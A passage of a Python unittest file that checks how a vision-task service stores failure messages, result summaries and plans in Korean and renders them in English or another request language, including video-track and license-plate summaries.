            for m in (i18n.Msg("text.join", first=i18n.clip(i18n.Msg("text.list", first=v, sep="", rest="b"), n2), rest="Z"),
                      i18n.Msg("confirm.local_start.with_own", why=i18n.Msg("confirm.local_start.binary_missing"), own=i18n.clip(i18n.Msg("model.search.hf_failed", error=v), n2)),
                      i18n.Msg("text.join", first=i18n.clip(i18n.Msg("run.fail.result_invalid", error=v), n2), rest=KO["RunFailuresAreReadInTheRequestLanguage.test_cut_sentences_carry_bounded_values_and_read_the_same.3"])):
                rec = {"w": ""}
                i18n.keep(rec, "w", m, cut=cut)
                for lang in ("ko", "en", "ja"):
                    want = i18n._cut(m.text(lang), cut, lang)
                    self.assertEqual(i18n.clip(m, cut).text(lang), want, (n2, cut, m.id, lang))
                    self.assertEqual(i18n.kept(rec, "w").text(lang), want, (n2, cut, m.id, lang))
                    if lang != "ko":
                        self.assertEqual(i18n.show(rec, lang=lang)["w"], want, (n2, cut, m.id, lang))
        self.assertEqual(i18n.clip(i18n.Msg("run.fail.result_invalid", error="x" * 5000), 600).params["text"].params["error"], "x" * 601)   # the original is unchanged
        self.assertEqual(len(i18n.Msg("run.fail.result_invalid", error="x" * 5000).params["error"]), 5000)

    def test_a_side_file_that_cannot_be_written_leaves_the_run_and_no_temporary_file(self):
        rid = "run_i18n_fail_unwritable"
        run = self.record(rid)
        (self.svc.store.run_dir(rid) / "messages.json").mkdir()                              # a folder sits at that path — the side file cannot be written
        self.svc._fail(run, "input_missing", i18n.Msg("run.fail.input_file_missing"), node_id="src")
        self.assertEqual((self.svc.store.get_run(rid)["state"], self.svc.store.get_run(rid)["error"]["message"]), ("failed", KO["RunFailuresAreReadInTheRequestLanguage.test_a_side_file_that_cannot_be_written_leaves_the_run_and_no_temporary_file.1"]))
        self.assertEqual(self.shown("en", rid)["error"]["message"], KO["RunFailuresAreReadInTheRequestLanguage.test_a_side_file_that_cannot_be_written_leaves_the_run_and_no_temporary_file.2"])   # the id could not be kept, so the written text as is
        self.assertEqual([p.name for p in self.svc.store.run_dir(rid).iterdir() if p.name.endswith(".tmp")], [])   # no half-written temp file is left behind

    def test_a_value_with_korean_only_grammar_takes_the_form_of_the_language(self):
        """i18n.forms(source form, other-language form) — uses a number with a Korean particle · counter attached (like '3 people' + the object particle) in one sentence template. Follows the language the outer message fell back to."""
        m = i18n.Msg("run.summary.photo.counted", concept=i18n.forms(KO["RunFailuresAreReadInTheRequestLanguage.test_a_value_with_korean_only_grammar_takes_the_form_of_the_language.1"], "person"), count=i18n.forms(KO["RunFailuresAreReadInTheRequestLanguage.test_a_value_with_korean_only_grammar_takes_the_form_of_the_language.2"], "3"), basis="b")
        self.assertEqual(m.text("ko"), KO["RunFailuresAreReadInTheRequestLanguage.test_a_value_with_korean_only_grammar_takes_the_form_of_the_language.3"])
        self.assertEqual(m.text("en"), "Count of 'person': 3 (b). There is no accuracy evidence yet.")
        self.assertEqual(m.text("ja"), m.text("en"))                                          # if missing in that language, the whole outer message goes English — the value takes the English form too
        self.assertEqual(self.under("en", lambda: i18n.forms(KO["RunFailuresAreReadInTheRequestLanguage.test_a_value_with_korean_only_grammar_takes_the_form_of_the_language.4"], "b").text()), "b")
        self.assertEqual(i18n.forms(i18n.Msg("run.summary.one_photo"), "x").text("ko"), KO["RunFailuresAreReadInTheRequestLanguage.test_a_value_with_korean_only_grammar_takes_the_form_of_the_language.5"])   # a form may be a message too
        self.assertEqual(i18n.stored(json.loads(json.dumps(m.as_dict()))).text("en"), m.text("en"))
        self.assertEqual(i18n.forms(None, None).text("en"), "")

    def test_a_finished_run_keeps_its_summary_in_korean_and_answers_in_the_request_language(self):
        """The one-line result: result.summary in run.json is source text, the ids and values are in the side file — responses use the request language. In English, target names are the known English names (the Korean word for person → person)."""
        from tasks.service import TaskService
        task = {"roles": [{"role_id": "person", "concept": KO["RunFailuresAreReadInTheRequestLanguage.test_a_finished_run_keeps_its_summary_in_korean_and_answers_in_the_request_language.1"]}], "conditions": [], "output": {"role_id": "person"}}
        data = {"items": [{"kind": "count", "role_id": "person", "scope": "frame", "value": 3}]}
        plan = {"nodes": [{"node_id": "det", "block": "detect", "params": {"score_min": 0.5}}]}
        m = TaskService._result_summary([KO["RunFailuresAreReadInTheRequestLanguage.test_a_finished_run_keeps_its_summary_in_korean_and_answers_in_the_request_language.2"]], task, data, plan, None)
        ko = KO["RunFailuresAreReadInTheRequestLanguage.test_a_finished_run_keeps_its_summary_in_korean_and_answers_in_the_request_language.3"]
        self.assertEqual((i18n.source_text(m), TaskService._not_reflected([KO["RunFailuresAreReadInTheRequestLanguage.test_a_finished_run_keeps_its_summary_in_korean_and_answers_in_the_request_language.4"]]) + TaskService._summary(task, data, plan, None)), (ko, ko))
        rid = "run_i18n_summary"
        run = self.record(rid)
        self.svc._finish(run, "succeeded", result={"complete": True, "summary": i18n.source_text(m), "data": {"spec_version": "efantas.data/v0", "run_id": rid, "items": []},
                                                   "evidence_ids": []}, summary_msg=m)
        stored = self.svc.store.get_run(rid)
        self.assertEqual((stored["state"], stored["result"]["summary"]), ("succeeded", ko))
        self.assertEqual(list(json.loads((self.svc.store.run_dir(rid) / "messages.json").read_text(encoding="utf-8"))), ["result.summary"])
        en = self.shown("en", rid)["result"]["summary"]
        self.assertEqual(en, KO["RunFailuresAreReadInTheRequestLanguage.test_a_finished_run_keeps_its_summary_in_korean_and_answers_in_the_request_language.5"])
        self.assertEqual(self.shown("ko", rid), stored)

    def test_summary_shapes_read_the_same_in_korean_and_fully_in_english(self):
        """The main branches (photo · condition verdict · waiting for confirmation · text reading · video · chosen target): the source text is the original text, and the English has no Korean outside data (target names · text read)."""
        from tasks.service import TaskService
        cases = [
            ({"roles": [{"role_id": "o", "concept": "car"}], "conditions": [{"condition_id": "c", "role_id": "o", "kind": "attribute", "attribute": "color", "operator": "equals", "value": "red"}],
              "output": {"role_id": "o"}},
             {"items": [{"kind": "predicate", "object_ref": {"object_id": "o_0"}, "value": "true"}, {"kind": "predicate", "object_ref": {"object_id": "o_1"}, "value": "unknown", "reason_code": "occluded"},
                        {"kind": "count", "role_id": "o", "scope": "frame", "value": 1}]},
             {"nodes": [{"node_id": "attr", "block": "attribute.color", "params": {}}]}, None,
             KO["RunFailuresAreReadInTheRequestLanguage.test_summary_shapes_read_the_same_in_korean_and_fully_in_english.1"]),
            ({"roles": [{"role_id": "p", "concept": KO["RunFailuresAreReadInTheRequestLanguage.test_summary_shapes_read_the_same_in_korean_and_fully_in_english.2"]}, {"role_id": "t", "concept": KO["RunFailuresAreReadInTheRequestLanguage.test_summary_shapes_read_the_same_in_korean_and_fully_in_english.3"], "parent_role_id": "p"}], "conditions": [], "output": {"role_id": "t"}},
             {"items": [{"kind": "detection", "object_ref": {"object_id": "t_0"}, "role_id": "t"}, {"kind": "text", "object_ref": {"object_id": "t_0"}, "status": "read", "text": KO["RunFailuresAreReadInTheRequestLanguage.test_summary_shapes_read_the_same_in_korean_and_fully_in_english.4"]}]},
             {"nodes": []}, None,
             KO["RunFailuresAreReadInTheRequestLanguage.test_summary_shapes_read_the_same_in_korean_and_fully_in_english.5"]),
            ({"roles": [{"role_id": "o", "concept": "person"}], "conditions": [], "output": {"role_id": "o"}},
             {"items": [{"kind": "detection", "object_ref": {"object_id": "o_0"}, "role_id": "o"}, {"kind": "count", "role_id": "o", "scope": "unique_tracks", "value": 1}]},
             {"nodes": [{"node_id": "src", "block": "source.video", "params": {"sample_fps": 2}}, {"node_id": "trk", "block": "track.video", "params": {"score_min": 0.5}}]},
             {"timeline": {"processed": {"effective_fps": 1, "stopped": "max_samples", "last_pts_s": 12.3},
                           "tracks": [{"track_ref": {"track_id": "o_0"}, "segments": [{"start_s": 0.5, "end_s": 2.25}], "counted": True}]}},
             KO["RunFailuresAreReadInTheRequestLanguage.test_summary_shapes_read_the_same_in_korean_and_fully_in_english.6"]),
        ]
        for task, data, plan, extra, ko in cases:
            m = TaskService._result_summary(None, task, data, plan, extra)
            self.assertEqual(i18n.source_text(m), ko)
            en = m.text("en")
            self.assertFalse(HANGUL.search(en.replace(KO["RunFailuresAreReadInTheRequestLanguage.test_summary_shapes_read_the_same_in_korean_and_fully_in_english.7"], "")), en)
            self.assertNotIn("{", en)
            self.assertEqual(m.text("ja"), en)

    def test_video_summaries_name_the_plate_reason_codes(self):
        """Videos have license plate conditions too — the text-side 'unknown' reasons (parent_ambiguous · text_not_read · text_not_found) are counted by name, not by code"""
        from tasks.service import TaskService
        task = {"roles": [{"role_id": "o", "concept": "car"}], "output": {"role_id": "o"},
                "conditions": [{"condition_id": "c", "role_id": "o", "kind": "attribute", "attribute": "color", "operator": "equals", "value": "red"}]}
        data = {"items": [{"kind": "count", "role_id": "o", "scope": "unique_tracks", "value": 1},
                          {"kind": "detection", "object_ref": {"object_id": "o_0"}, "role_id": "o"},
                          {"kind": "predicate", "object_ref": {"object_id": "o_0"}, "value": "true"}]
                         + [{"kind": "predicate", "object_ref": {"object_id": f"o_{i}"}, "value": "unknown", "reason_code": code}
                            for i, code in enumerate(("parent_ambiguous", "text_not_read", "text_not_found"), 1)]}
        plan = {"nodes": [{"node_id": "src", "block": "source.video", "params": {"sample_fps": 2}}, {"node_id": "trk", "block": "track.video", "params": {"score_min": 0.5}}]}
        extra = {"timeline": {"processed": {"effective_fps": 2}, "tracks": [{"track_ref": {"track_id": "o_0"}, "segments": [{"start_s": 0.5, "end_s": 2.0}], "counted": True}]}}
        m = TaskService._result_summary(None, task, data, plan, extra)
        self.assertIn(KO["RunFailuresAreReadInTheRequestLanguage.test_video_summaries_name_the_plate_reason_codes.1"], i18n.source_text(m))
        en = m.text("en")
        self.assertIn("unknown 3 (unclear which vehicle the plate belongs to: 1, text not read: 1, no text detected: 1)", en)
        self.assertFalse(HANGUL.search(en), en)

    def test_english_names_are_readable_and_odd_inputs_read_as_before(self):
        """English target names are readable names instead of the detector's run-together names (tvmonitor …) — the source text is what the user wrote. Inputs the contract does not accept (conditions without a role · codes equal to a Korean name ·
        video records odd in two places) give the same text · same exceptions as in the original code."""
        from tasks.service import TaskService
        det = {"nodes": [{"node_id": "det", "block": "detect", "params": {"score_min": 0.5}}]}
        for concept, ko, en in ((KO["RunFailuresAreReadInTheRequestLanguage.test_english_names_are_readable_and_odd_inputs_read_as_before.1"], KO["RunFailuresAreReadInTheRequestLanguage.test_english_names_are_readable_and_odd_inputs_read_as_before.2"], "Count of 'potted plant': 2"), ("TV", KO["RunFailuresAreReadInTheRequestLanguage.test_english_names_are_readable_and_odd_inputs_read_as_before.3"], "Count of 'TV/monitor': 2"), ("tvmonitor", KO["RunFailuresAreReadInTheRequestLanguage.test_english_names_are_readable_and_odd_inputs_read_as_before.4"], "Count of 'TV/monitor': 2"),
                                (KO["RunFailuresAreReadInTheRequestLanguage.test_english_names_are_readable_and_odd_inputs_read_as_before.5"], KO["RunFailuresAreReadInTheRequestLanguage.test_english_names_are_readable_and_odd_inputs_read_as_before.6"], "Count of 'airplane': 2"), (KO["RunFailuresAreReadInTheRequestLanguage.test_english_names_are_readable_and_odd_inputs_read_as_before.7"], KO["RunFailuresAreReadInTheRequestLanguage.test_english_names_are_readable_and_odd_inputs_read_as_before.8"], "Count of 'dining table': 2"), (KO["RunFailuresAreReadInTheRequestLanguage.test_english_names_are_readable_and_odd_inputs_read_as_before.9"], KO["RunFailuresAreReadInTheRequestLanguage.test_english_names_are_readable_and_odd_inputs_read_as_before.10"], "Count of 'person': 2")):
            m = TaskService._result_summary(None, {"roles": [{"role_id": "o", "concept": concept}], "conditions": [], "output": {"role_id": "o"}},
                                            {"items": [{"kind": "count", "role_id": "o", "scope": "frame", "value": 2}]}, det, None)
            self.assertTrue(i18n.source_text(m).startswith(ko), (concept, i18n.source_text(m)))
            self.assertTrue(m.text("en").startswith(en), (concept, m.text("en")))
        pv = [{"kind": "predicate", "object_ref": {"object_id": "o_0"}, "value": "true"}, {"kind": "predicate", "object_ref": {"object_id": "o_1"}, "value": "false"}]
        no_role = {"roles": [{"role_id": "o", "concept": "car"}], "output": {"role_id": "o"},
                   "conditions": [{"condition_id": "c", "kind": "attribute", "attribute": "color", "operator": "equals", "value": "red"}]}
        self.assertEqual(i18n.source_text(TaskService._result_summary(None, no_role, {"items": pv}, {"nodes": []}, None)),
                         KO["RunFailuresAreReadInTheRequestLanguage.test_english_names_are_readable_and_odd_inputs_read_as_before.11"])
        plates = {"roles": [{"role_id": "t", "concept": KO["RunFailuresAreReadInTheRequestLanguage.test_english_names_are_readable_and_odd_inputs_read_as_before.12"]}], "conditions": [], "output": {"role_id": "t"}}
        unread = {"items": [{"kind": "detection", "object_ref": {"object_id": f"t_{i}"}, "role_id": "t"} for i in (0, 1)]
                  + [{"kind": "text", "object_ref": {"object_id": "t_0"}, "status": "unreadable", "text": None, "reason_code": "ocr_low_confidence"},
                     {"kind": "text", "object_ref": {"object_id": "t_1"}, "status": "unreadable", "text": None, "reason_code": KO["RunFailuresAreReadInTheRequestLanguage.test_english_names_are_readable_and_odd_inputs_read_as_before.13"]}]}
        self.assertIn(KO["RunFailuresAreReadInTheRequestLanguage.test_english_names_are_readable_and_odd_inputs_read_as_before.14"], i18n.source_text(TaskService._result_summary(None, plates, unread, {"nodes": []}, None)))
        video = {"roles": [{"role_id": "o", "concept": "person"}], "conditions": [], "output": {"role_id": "o"}}
        vdata = {"items": [{"kind": "count", "role_id": "o", "scope": "unique_tracks", "value": 1}, {"kind": "detection", "object_ref": {"object_id": "o_0"}, "role_id": "o"}]}
        vplan = {"nodes": [{"node_id": "src", "block": "source.video", "params": {"sample_fps": 2}}]}
        with self.assertRaises(KeyError):                                                     # the unknown session_ code comes first (even if the time is text)
            TaskService._result_summary(None, video, vdata, vplan, {"timeline": {"processed": {"stopped": "session_ended", "last_pts_s": "12"}, "tracks": []}})
        with self.assertRaises(ValueError):                                                   # the start of the interval is resolved first (even without an end)
            TaskService._result_summary(None, video, vdata, vplan, {"timeline": {"processed": {}, "tracks": [{"track_ref": {"track_id": "o_0"}, "counted": True,
                                                                                                                "segments": [{"start_s": "a"}]}]}})
        reading = {"roles": [{"role_id": "p", "concept": None}, {"role_id": "t", "concept": KO["RunFailuresAreReadInTheRequestLanguage.test_english_names_are_readable_and_odd_inputs_read_as_before.15"], "parent_role_id": "p"}], "output": {"role_id": "t"},
                   "conditions": [{"condition_id": "c", "role_id": "p", "kind": "attribute", "attribute": "color", "operator": "equals"}]}
        with self.assertRaises(AttributeError):                                               # the parent name is resolved first (even without a condition value)
            TaskService._result_summary(None, reading, {"items": [{"kind": "detection", "object_ref": {"object_id": "p_0"}, "role_id": "p"},
                                                                  {"kind": "predicate", "object_ref": {"object_id": "p_0"}, "value": "true"}]}, {"nodes": []}, None)
        # following a chosen target: the track label (a detector word) is also a readable name in English. If this target's events are not in the stored list (capped), the source text is as in the original code,
        # and the English says 'none' instead of an unfounded 'visible until the end'
        sel = {"roles": [{"role_id": "o", "concept": "TV"}], "output": {"role_id": "o"},
               "conditions": [{"condition_id": "s", "role_id": "o", "kind": "attribute", "attribute": "selected", "operator": "equals", "value": "run_x:o_t3"}]}
        sdata = {"items": [{"kind": "detection", "object_ref": {"object_id": "o_t3"}, "role_id": "o"}, {"kind": "predicate", "object_ref": {"object_id": "o_t3"}, "value": "true"}]}
        splan = {"nodes": [{"node_id": "src", "block": "source.video", "params": {"sample_fps": 2}}, {"node_id": "trk", "block": "track.video", "params": {"score_min": 0.5}}]}
        track = {"track_ref": {"track_id": "o_t3"}, "selected": True, "label": "tvmonitor", "visible_s": 6.5, "segments": [{"start_s": 900.0, "end_s": 903.0}]}
        events = [{"track_ref": {"track_id": "o_t3"}, "type": "appeared", "pts_s": 900.0, "segment": 1}, {"track_ref": {"track_id": "o_t3"}, "type": "disappeared", "pts_s": 903.0, "segment": 1}]
        for evs, ko, en in ((events, KO["RunFailuresAreReadInTheRequestLanguage.test_english_names_are_readable_and_odd_inputs_read_as_before.16"],
                             "Followed the selected target (o_t3 TV/monitor): appeared 1 time(s), visible for 6.5 s in total. Events: appeared at 900.0 s, disappeared at 903.0 s. ("),
                            ([], KO["RunFailuresAreReadInTheRequestLanguage.test_english_names_are_readable_and_odd_inputs_read_as_before.17"],
                             "Followed the selected target (o_t3 TV/monitor): appeared 1 time(s), visible for 6.5 s in total. Events: none stored for this target. (")):
            m = TaskService._result_summary(None, sel, sdata, splan, {"timeline": {"processed": {"effective_fps": 2}, "selection": {"matched": True}, "tracks": [track], "events": evs}})
            self.assertTrue(i18n.source_text(m).startswith(ko), i18n.source_text(m))
            self.assertTrue(m.text("en").startswith(en), m.text("en"))
            self.assertNotIn("visible to the end", m.text("en"))
        # the list was cut at the cap and this target's later events are missing (only the early part stored) — the source text says 'visible until the end' as in the original code, the English says events may be missing
        late = {**track, "visible_s": 45.0, "segments": [{"start_s": 5.0, "end_s": 30.0}, {"start_s": 150.0, "end_s": 170.0}]}
        early = [{"track_ref": {"track_id": "o_t3"}, "type": "appeared", "pts_s": 5.0, "segment": 1}, {"track_ref": {"track_id": "o_t3"}, "type": "disappeared", "pts_s": 30.0, "segment": 1}]
        for total, en_tail in ((2402, "Events: appeared at 5.0 s, disappeared at 30.0 s; later events may be missing (the stored event list is capped). ("),
                               (None, "Events: appeared at 5.0 s, disappeared at 30.0 s, visible to the end. (")):
            tl = {"processed": {"effective_fps": 2}, "selection": {"matched": True}, "tracks": [late], "events": early, **({"events_total": total} if total else {})}
            m = TaskService._result_summary(None, sel, sdata, splan, {"timeline": tl})
            self.assertIn(KO["RunFailuresAreReadInTheRequestLanguage.test_english_names_are_readable_and_odd_inputs_read_as_before.18"], i18n.source_text(m))
            self.assertIn(en_tail, m.text("en"))
        # more than eight events · intervals: the source text gets ' …' as in the original code, the English '… and N more' — never '….'
        many = {**track, "segments": [{"start_s": float(i * 10), "end_s": float(i * 10 + 4)} for i in range(5)]}
        evs10 = [{"track_ref": {"track_id": "o_t3"}, "type": ("appeared" if i == 0 else "reappeared") if k == 0 else "disappeared", "pts_s": float(i * 10 + 4 * k), "segment": i + 1}
                 for i in range(5) for k in (0, 1)]
        m = TaskService._result_summary(None, sel, sdata, splan, {"timeline": {"processed": {"effective_fps": 2}, "selection": {"matched": True}, "tracks": [many], "events": evs10}})
        self.assertIn(KO["RunFailuresAreReadInTheRequestLanguage.test_english_names_are_readable_and_odd_inputs_read_as_before.19"], i18n.source_text(m))
        self.assertIn("disappeared at 34.0 s and 2 more. (", m.text("en"))
        self.assertNotIn("…", m.text("en"))
        # an ordinary run that was not cut (the worker writes events_total = the stored count), and a cut one where this target's last disappearance is stored, get no extra remark
        last_gone = early + [{"track_ref": {"track_id": "o_t3"}, "type": "reappeared", "pts_s": 150.0, "segment": 2},
                             {"track_ref": {"track_id": "o_t3"}, "type": "disappeared", "pts_s": 170.0, "segment": 2}]
        for evs, total, en_tail in ((early, len(early), "disappeared at 30.0 s, visible to the end. ("),
                                    (last_gone, 2402, "reappeared at 150.0 s, disappeared at 170.0 s. (")):
            tl = {"processed": {"effective_fps": 2}, "selection": {"matched": True}, "tracks": [late], "events": evs, "events_total": total}
            m = TaskService._result_summary(None, sel, sdata, splan, {"timeline": tl})
            self.assertIn(en_tail, m.text("en"))
            self.assertNotIn("later events may be missing", m.text("en"))
        # the three tails of appearance intervals: beyond 3 intervals per target · 4 targets · 8 person intervals, the source text gets ' …', the English the exact count (the target tail is separate from the interval tail)
        plain = {"roles": [{"role_id": "o", "concept": "person"}], "conditions": [], "output": {"role_id": "o"}}

        def tr(i, nseg):
            return {"track_ref": {"track_id": f"o_{i}"}, "counted": True, "segments": [{"start_s": float(10 * i + 2 * k), "end_s": float(10 * i + 2 * k + 1)} for k in range(nseg)]}
        six = [tr(0, 1), tr(1, 1), tr(2, 1), tr(3, 5), tr(4, 1), tr(5, 1)]
        pdata = {"items": [{"kind": "count", "role_id": "o", "scope": "unique_tracks", "value": 6}] + [{"kind": "detection", "object_ref": {"object_id": f"o_{i}"}, "role_id": "o"} for i in range(6)]}
        m = TaskService._result_summary(None, plain, pdata, splan, {"timeline": {"processed": {"effective_fps": 2}, "tracks": six}})
        self.assertTrue(i18n.source_text(m).endswith(KO["RunFailuresAreReadInTheRequestLanguage.test_english_names_are_readable_and_odd_inputs_read_as_before.20"]), i18n.source_text(m))
        self.assertTrue(m.text("en").endswith("o_3 30.0–31.0 s, 32.0–33.0 s, 34.0–35.0 s and 2 more; and 2 more target(s)."), m.text("en"))
        itask = {"roles": [{"role_id": "o", "concept": "person"}], "output": {"role_id": "o"},
                 "conditions": [{"condition_id": "c", "role_id": "o", "kind": "attribute", "attribute": "identity", "operator": "equals", "value": "ref_x"}]}
        idata = {"items": [{"kind": "count", "role_id": "o", "scope": "appearances", "value": 10}, {"kind": "detection", "object_ref": {"object_id": "o_0"}, "role_id": "o"},
                           {"kind": "predicate", "object_ref": {"object_id": "o_0"}, "value": "true"}]}
        spans10 = [{"start_s": float(i * 3), "end_s": float(i * 3 + 1)} for i in range(10)]
        m = TaskService._result_summary(None, itask, idata, splan, {"timeline": {"processed": {"effective_fps": 2}, "tracks": [tr(0, 1)], "identity": {"segments": spans10, "visible_s": 10.0}}})
        self.assertIn(KO["RunFailuresAreReadInTheRequestLanguage.test_english_names_are_readable_and_odd_inputs_read_as_before.21"], i18n.source_text(m))
        self.assertIn("21.0–22.0 s and 2 more.", m.text("en"))

    def test_the_onnx_detector_error_carries_the_id(self):
        from tasks import onnx_det
        e = onnx_det.OnnxError("model_output_changed", i18n.Msg("run.fail.model_output_changed"))
        self.assertEqual((e.message, str(e), e.msg.id, e.details), (KO["RunFailuresAreReadInTheRequestLanguage.test_the_onnx_detector_error_carries_the_id.1"], KO["RunFailuresAreReadInTheRequestLanguage.test_the_onnx_detector_error_carries_the_id.2"], "run.fail.model_output_changed", {}))
        plain = onnx_det.OnnxError("format_not_supported", KO["RunFailuresAreReadInTheRequestLanguage.test_the_onnx_detector_error_carries_the_id.3"], {"a": 1})
        self.assertEqual((plain.message, plain.msg, plain.details), (KO["RunFailuresAreReadInTheRequestLanguage.test_the_onnx_detector_error_carries_the_id.4"], None, {"a": 1}))


_MANIFEST8 = {"device": "pc-local", "layers": {
    "detector": {"card_id": "hf:PekingU/rtdetr_r18vd_coco_o365", "hf_id": "PekingU/rtdetr_r18vd_coco_o365", "engine": "rtdetr_r18_u8_fp16.engine",
                 "classes": ["person", "car", "truck", "bus", "dog"], "targets": {"vehicle": ["car", "truck", "bus"]}, "input_hw": [640, 640]},
    "attribute_matcher": {"card_id": "hf:flavour/CLIP-ViT-B-16-DataComp.XL-s13B-b90K", "hf_id": "flavour/CLIP-ViT-B-16-DataComp.XL-s13B-b90K",
                          "engine": "clip_b16_u8_fp16.engine"}}}


class _Device:
    """Device state for plan tests: the deployment record in a temporary runtime folder (no engine files) + overrides only the 'present/absent' of real function results. Neither calls nor downloads a model."""
    NAMES = ("detector", "matcher", "open_detector", "plate_detector", "ocr_models", "ocr_aux", "reid_model", "verifier", "file_sha256")

    def __init__(self, root: Path, ready: bool):
        self.root, self.ready = root, ready

    def __enter__(self):
        from tasks import device, model_library
        self.old, self.old_status, self.old_env = {n: getattr(device, n) for n in self.NAMES}, model_library.status, os.environ.get("EFANTAS_RUNTIME_DIR")
        rt = self.root / "runtime8"
        rt.mkdir(parents=True, exist_ok=True)
        (rt / "deploy_manifest.json").write_text(json.dumps(_MANIFEST8), encoding="utf-8")
        os.environ["EFANTAS_RUNTIME_DIR"] = str(rt)
        o, r = self.old, self.ready
        device.detector = lambda: (lambda d: d and {**d, "engine_exists": r, "engine_path": str(rt / "d.engine")})(o["detector"]())
        device.matcher = lambda: (lambda m: m and {**m, "engine_exists": r, "text_model_cached": r, "engine_path": str(rt / "m.engine")})(o["matcher"]())
        device.open_detector = lambda: (lambda d: d and {**d, "weights_cached": r})(o["open_detector"]())
        device.plate_detector = lambda: (lambda d: d and {**d, "weights_cached": r})(o["plate_detector"]())
        device.ocr_models = lambda: (lambda d: {**d, "package": r, "models": {k: {**v, "sha256_ok": r} for k, v in d["models"].items()}})(o["ocr_models"]())
        device.ocr_aux = lambda: {k: ({**v, "sha256_ok": r} if isinstance(v, dict) else v) for k, v in o["ocr_aux"]().items()}
        device.reid_model = lambda: {**o["reid_model"](), "ready": False}
        device.verifier = lambda: {**o["verifier"](), "cached": r}
        device.file_sha256 = lambda p: "ef" * 32
        model_library.status = lambda rec: {**self.old_status(rec), "weights_cached": r}
        return self

    def __exit__(self, *a):
        from tasks import device, model_library
        for n, f in self.old.items():
            setattr(device, n, f)
        model_library.status = self.old_status
        if self.old_env is None:
            os.environ.pop("EFANTAS_RUNTIME_DIR", None)
        else:
            os.environ["EFANTAS_RUNTIME_DIR"] = self.old_env


def _at(obj, path):
    parent, key = i18n._slot(obj, path)
    return None if parent is None else parent[key]


def _has_msg(o) -> bool:
    return isinstance(o, i18n.Msg) or (isinstance(o, dict) and any(_has_msg(v) for v in o.values())) or (isinstance(o, list) and any(_has_msg(v) for v in o))


class PlanSentencesFollowTheRequestLanguage(unittest.TestCase):
    """The sentences of a stored plan (readiness reasons · alternatives · quality descriptions · license obligations and basis) are written into the plan document as source text (Korean) as is, with the ids and values in the version's side file —
    rendered in the request language in responses (POST · GET /plans, the 409 at run start, the run's quality description). The plan's bytes · fingerprint · contract are unchanged (comparison: 2,940 cases byte-identical to HEAD)."""
    FIELDS = ("readiness.reasons.0.message", "readiness.alternatives.0", "quality.scope", "licenses.0.obligations.0", "licenses.0.evidence.0.description")
    HANGUL = KO["PlanSentencesFollowTheRequestLanguage.1"]

    @classmethod
    def setUpClass(cls):
        import cv2
        import numpy as np
        from tasks.service import TaskService
        cls.root = Path(tempfile.mkdtemp(prefix="i18n_plan8_"))
        cls.svc = TaskService(root=cls.root / "svc", server_instance_id="srv_i18n_plan8")
        p = cls.root / "gray.png"
        cv2.imwrite(str(p), np.full((48, 64, 3), 127, np.uint8))
        cls.inp = cls.svc.register_path(str(p))
        cls.n = 0

    @classmethod
    def tearDownClass(cls):
        import shutil
        shutil.rmtree(cls.root, ignore_errors=True)

    def task(self, concept="person", conditions=(), unexpressed=None) -> str:
        type(self).n += 1
        tid = f"task_plan8_{self.n}"
        conds = [dict(c) for c in conditions]
        ids = [{"op": "condition", "condition_id": c["condition_id"]} for c in conds]
        self.svc.put_task({"spec_version": "efantas.task/v0", "task_id": tid, "request": "r", "action": "find", "inputs": [{"input_id": self.inp["input_id"], "kind": "image"}],
                           "roles": [{"role_id": "o", "concept": concept}], "conditions": conds, "output": {"kind": "answer", "evidence": ["boxes"], "role_id": "o"},
                           "constraints": {}, **({"match": {"semantics": "strict", "expr": ids[0] if len(ids) == 1 else {"op": "all", "args": ids}}} if ids else {})})
        if unexpressed:
            self.svc.store.put_task_note(tid, {"unexpressed": unexpressed})
        return tid

    def in_lang(self, lang, fn):
        tok = i18n.use(lang)
        try:
            return fn()
        finally:
            i18n.reset(tok)

    def test_the_plan_is_stored_in_korean_and_answered_in_the_request_language(self):
        import re
        from tasks import contract
        top = {"condition_id": "a1", "role_id": "o", "kind": "attribute", "attribute": "top.color", "operator": "equals", "value": "red"}
        with _Device(self.root, ready=False):
            tid = self.task(conditions=[top], unexpressed=["on the left"])
            en = self.in_lang("en", lambda: self.svc.shown_plan(self.svc.make_plan(tid)))
            ko_tid = self.task(conditions=[top], unexpressed=["on the left"])
            ko = self.svc.make_plan(ko_tid)                                  # a request without a language header (MCP) — source text as is
        pid = en["plan"]["plan_id"]
        stored, sha = self.svc.store.get_plan(pid, 1)
        self.assertEqual((en["plan"]["readiness"]["state"], en["plan_sha256"]), ("needs_setup", sha))
        for path in self.FIELDS:
            self.assertRegex(_at(stored, path), self.HANGUL, path)               # the stored plan is source text (Korean) — regardless of the language of the request that made it
            self.assertNotRegex(_at(en["plan"], path), self.HANGUL, path)
            self.assertEqual(_at(stored, path), _at(ko["plan"], path), path)    # the same text as the plan for the same task made in Korean
        self.assertTrue(en["plan"]["quality"]["scope"].startswith("These parts of the request could not be put into the task spec and are not reflected in this plan: 'on the left'. "))
        self.assertEqual(en["readiness"], en["plan"]["readiness"])              # the app compares the two — same text
        contract.validate("plan", en["plan"])                                  # the app validates the received plan against the contract
        self.assertEqual({k: en["plan"][k] for k in en["plan"] if k not in ("readiness", "quality", "licenses")},
                         {k: stored[k] for k in stored if k not in ("readiness", "quality", "licenses")})   # everything other than the sentence fields is unchanged
        got = self.in_lang("en", lambda: self.svc.shown_plan(self.svc.get_plan(pid)))
        self.assertEqual((got["plan"], got["plan_sha256"]), (en["plan"], sha))  # reading again gives the same text · same fingerprint
        self.assertEqual(self.svc.shown_plan(self.svc.get_plan(pid))["plan"], stored)
        self.assertEqual(self.in_lang("ko", lambda: self.svc.shown_plan(self.svc.get_plan(pid)))["plan"], stored)
        self.assertEqual(self.in_lang("ja", lambda: self.svc.shown_plan(self.svc.get_plan(pid)))["plan"], en["plan"])   # a language without a translation gets English
        self.assertEqual((en["plan_facts"], got["plan_facts"]), ({"plan_id": pid, "plan_revision": 1, "excluded_references": 0},) * 2)
        self.assertNotIn("excluded_references", {k for k in en["plan"]})        # no field is added to the plan document (contract)
        self.assertEqual(re.findall(self.HANGUL, json.dumps(en["plan"]["licenses"], ensure_ascii=False)), [])

    def test_a_part_that_may_be_in_a_text_condition_reads_as_a_check_in_the_plan_and_the_answer(self):
        """'Included' hints: if the plan has that text condition exactly (id · operator · value · same task · 'and' in the verdict expression), the quality description and the answer list it
        separately, with the condition, as 'check that it matches' instead of 'could not capture' — other parts as before. The memo's hints are rebuilt from the task and only matching ones are used: if value · operator · id · target name differ,
        the fingerprint is missing or it is another task, the length · position do not line up, or the condition is under a 'not', it is 'could not capture' as before. Rendered in the request language."""
        from tasks.service import TaskService
